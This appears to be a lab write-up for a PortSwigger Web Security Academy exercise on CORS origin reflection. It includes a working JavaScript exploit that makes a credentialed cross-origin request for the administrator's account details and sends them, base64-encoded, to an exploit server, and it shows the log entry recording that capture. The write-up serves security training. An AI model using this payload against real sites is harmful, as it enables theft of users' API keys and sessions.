---
title: "CORS Basic Reflection of Origin | PortSwigger"
description: >-
  CORS Basic Reflection of Origin notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: shuffle
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CORS Basic Reflection of Origin

### CORS Vulnerability with Basic Origin Reflection

{% embed URL="https://portswigger.net/web-security/CORS/lab-basic-origin-reflection-attack" %}

Using an overly permissive CORS configuration (the server trusts any origin) to retrieve the API key from the administrator via a cross-origin query with `credentials` and send the response to our exploit server. Exercise is resolved when the API administrator key is submitted to the exploit server.

<figure><img src="../../.gitbook/assets/{E93C2481-C3DD-4491-9718-04255A525A5E}.png" alt=""><figcaption></figcaption></figure>

* Credentials provided to connect: `wiener:peter`.
* The page side code recovers the API key from `/accountDetails` and displays:

```javascript
<script>
 fetch('/accountDetails', {credentials:'include'})
  .then(r => r.json())
  .then(j => document.getElementById('apikey').innerText = j.apikey)
</script>
```

<figure><img src="../../.gitbook/assets/{5B981217-EB8B-46B6-866E-BF2EE614164B}.png" alt=""><figcaption></figcaption></figure>

The headers indicate `Access-Control-Allow-Credentials: true` (the server accepts requests with cookies/credentials).

<figure><img src="../../.gitbook/assets/{71DD19DE-AF24-4A33-9628-97AF33D459CA}.png" alt=""><figcaption></figcaption></figure>

* By testing a query with the `Origin: jord4n.pro` header, the answer is returned (the reflected origin is accepted).

```javascript
Origin: jord4n.pro
```

* The server reflects/allows the origin sent, so a page controlled by the attacker can perform a `XMLHttpRequest` or `fetch` to `/accountDetails` by including the victim's cookies (`withCredentials = true`) and recover the JSON answer containing the API key.

<figure><img src="../../.gitbook/assets/{8E97639D-16A3-4758-BB50-FD30CC1BD87E}.png" alt=""><figcaption></figcaption></figure>

```javascript
<script>
  var req=new XMLHttpRequests();
  req.open("GET", "https://0a9d00860350062c82d5244e009500e7.web-security-academy.net/accountDetails", true);
  req.withCredentials = true;
  req.send();
</script>
```

<figure><img src="../../.gitbook/assets/{90E8F329-5B26-4B3B-BB2C-426417A091F1}.png" alt="" width="483"><figcaption></figcaption></figure>

Once the answer is read, it can be transmitted to the server (e.g. by encoding base64) for harvest.

```javascript
<script>
  var req=new XMLHttpRequest();
  req.onload = function(){
     location = "https://exploit-0aca00f703c106bc82ac23560133003f.exploit-server.net/?apiKey=" + btoa(req.responseText);
};
  req.open("GET", "https://0a9d00860350062c82d5244e009500e7.web-security-academy.net/accountDetails", true);
  req.withCredentials = true;
  req.send();
</script>
```

<figure><img src="../../.gitbook/assets/{34B08A80-EEF4-46A7-9741-E8D38F8DB848}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```
10.0.3.6        2025-10-29 20:19:37 +0000 "GET /?apiKey=ewogICJ1c2VybmFtZSI6ICJhZG1pbmlzdHJhdG9yIiwKICAiZW1haWwiOiAiIiwKICAiYXBpa2V5IjogIjg2cWk4Mnh2TUdDOUdyV2dYY1RPdUN4bnVCQU9Gd3VEIiwKICAic2Vzc2lvbnMiOiBbCiAgICAiS240MzN2QVpqWU1WUTZTUE1JTmx4YzY5aHFjNVg1M24iCiAgXQp9 HTTP/1.1" 200 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
```
{% endcode %}

The operating server received a GET query containing the encoded response, for example:

<figure><img src="../../.gitbook/assets/{BCA617FC-24D1-4D74-A8E9-063DEC8A4C3C}.png" alt=""><figcaption></figcaption></figure>
